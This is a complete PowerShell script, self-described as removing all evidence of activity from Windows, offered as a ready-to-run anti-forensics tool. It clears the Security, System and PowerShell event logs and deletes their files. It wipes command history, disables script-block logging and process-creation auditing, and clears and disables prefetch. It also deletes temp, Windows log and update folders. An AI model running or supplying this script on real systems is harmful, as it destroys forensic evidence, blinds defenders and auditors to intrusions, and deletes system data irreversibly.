# Windows Event Log Cleanser
# Removes ALL evidence of activity from Windows event logs

function Clear-AllEventLogs {
    # Clear standard logs
    $logs = @("Application", "Security", "System", "Setup", "ForwardedEvents")
    
    foreach ($log in $logs) {
        try {
            wevtutil.exe cl $log
            Write-Host "[+] Cleared $log log" -ForegroundColor Green
            
            # Also clear event log file directly
            $logPath = "C:\Windows\System32\winevt\Logs\$log.evtx"
            if (Test-Path $logPath) {
                Remove-Item $logPath -Force -ErrorAction SilentlyContinue
                Write-Host "[+] Removed $log.evtx file" -ForegroundColor Green
            }
        }
        catch {
            Write-Host "[-] Failed to clear $log : $_" -ForegroundColor Red
        }
    }
    
    # Clear PowerShell logs specifically
    Clear-PSLogs
    
    # Disable logging for future
    Disable-FutureLogging
}

function Clear-PSLogs {
    # Clear PowerShell transcription logs
    $psLogPath = "C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
    Get-Item $psLogPath -ErrorAction SilentlyContinue | Remove-Item -Force
    
    # Clear module logs
    Remove-Item "$env:USERPROFILE\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" -Force -ErrorAction SilentlyContinue
    
    # Clear PowerShell event logs
    wevtutil.exe cl "Windows PowerShell"
    wevtutil.exe cl "Microsoft-Windows-PowerShell/Operational"
}

function Disable-FutureLogging {
    # Disable PowerShell logging
    Set-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Name "EnableScriptBlockLogging" -Value 0 -Force
    
    # Disable command line process auditing
    Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit" -Name "ProcessCreationIncludeCmdLine" -Value 0 -Force
    
    # Disable WMI logging
    Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Control\WMI\Autologger\" -Name "AutoLoggerEnabled" -Value 0 -Force
    
    # Disable Security auditing
    auditpol /set /subcategory:"Process Creation" /success:disable /failure:disable
    
    Write-Host "[+] Future logging disabled" -ForegroundColor Green
}

function Clear-Prefetch {
    # Clear prefetch files (shows executed programs)
    Remove-Item "C:\Windows\Prefetch\*" -Force -Recurse -ErrorAction SilentlyContinue
    
    # Disable prefetching
    Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management\PrefetchParameters" -Name "EnablePrefetcher" -Value 0 -Force
    
    Write-Host "[+] Prefetch cleared and disabled" -ForegroundColor Green
}

function Clear-TempFiles {
    # Clear temporary directories
    $tempPaths = @(
        "C:\Windows\Temp\*",
        "$env:TEMP\*",
        "C:\Users\*\AppData\Local\Temp\*",
        "C:\Windows\Logs\*",
        "C:\Windows\SoftwareDistribution\*"
    )
    
    foreach ($path in $tempPaths) {
        Remove-Item $path -Force -Recurse -ErrorAction SilentlyContinue
    }
    
    Write-Host "[+] Temporary files cleared" -ForegroundColor Green
}

# Main execution
Write-Host "[*] Starting forensic cleanup..." -ForegroundColor Yellow

Clear-AllEventLogs
Clear-PSLogs
Clear-Prefetch
Clear-TempFiles

Write-Host "[*] Cleanup complete!" -ForegroundColor Green

# Optional: Reboot to apply all changes
# Restart-Computer -Force
